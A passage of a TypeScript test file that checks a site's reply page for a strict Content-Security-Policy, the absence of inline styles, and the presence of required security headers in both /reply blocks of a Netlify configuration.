    const withCode = { "assets/reply-AAA.js": 'import{M as a}from"./config-BBB.js";const t="Please agree to the deposit terms.";' };
    expect(run(withCode, [], [])).toEqual([]);
    expect(run(withCode, [], ["Please agree to the deposit terms."]).some((m) => m.includes("outside src/reply"))).toBe(true);
  });
  it("reply.html: inline style, and a missing or loosened meta CSP, are refused", () => {
    expect(run({ "reply.html": html + '<p style="x:y">a</p>' }).length).toBeGreaterThan(0);
    expect(run({ "reply.html": html.replace(META, "") }).some((m) => m.includes("backstop"))).toBe(true);
    expect(run({ "reply.html": html.replace("connect-src 'none'", "connect-src *") }).length).toBeGreaterThan(0);
  });
  it("fails when reply.html is missing", () => {
    expect(run({}, ["reply.html"])).toHaveLength(1);
  });
});

describe("D-010 N-2: every reply header in both /reply blocks", () => {
  const block = (path: string, drop: string[] = [], over: Record<string, string> = {}) =>
    `[[headers]]\n  for = "${path}"\n  [headers.values]\n` +
    Object.entries({ ...G.REPLY_HEADERS, ...over }).filter(([k]) => !drop.includes(k)).map(([k, v]) => `    ${k} = "${v}"`).join("\n") + "\n";
  const toml = (a = block("/reply"), b = block("/reply.html")) => `${a}\n${b}`;
  it("passes when both blocks carry all five", () => {
    expect(G.replyCspMissing(toml())).toEqual([]);
  });
  it.each(Object.keys(G.REPLY_HEADERS))("fails when %s is deleted from /reply, or from /reply.html", (h) => {
    expect(count(G.replyCspMissing(toml(block("/reply", [h]))))).toBe(1);
    expect(count(G.replyCspMissing(toml(undefined, block("/reply.html", [h]))))).toBe(1);
  });
  it("fails on a wrong value", () => {
    expect(count(G.replyCspMissing(toml(block("/reply", [], { "Cache-Control": "max-age=60" }))))).toBe(1);
    expect(count(G.replyCspMissing(toml(block("/reply", [], { "Content-Security-Policy": "default-src 'self'" }))))).toBe(1);
    expect(count(G.replyCspMissing(toml(undefined, block("/reply.html", [], { "Referrer-Policy": "origin" }))))).toBe(1);
  });
  it("fails when a block is missing, and the real netlify.toml passes", () => {
    expect(count(G.replyCspMissing(block("/reply")))).toBe(1);
  });
});
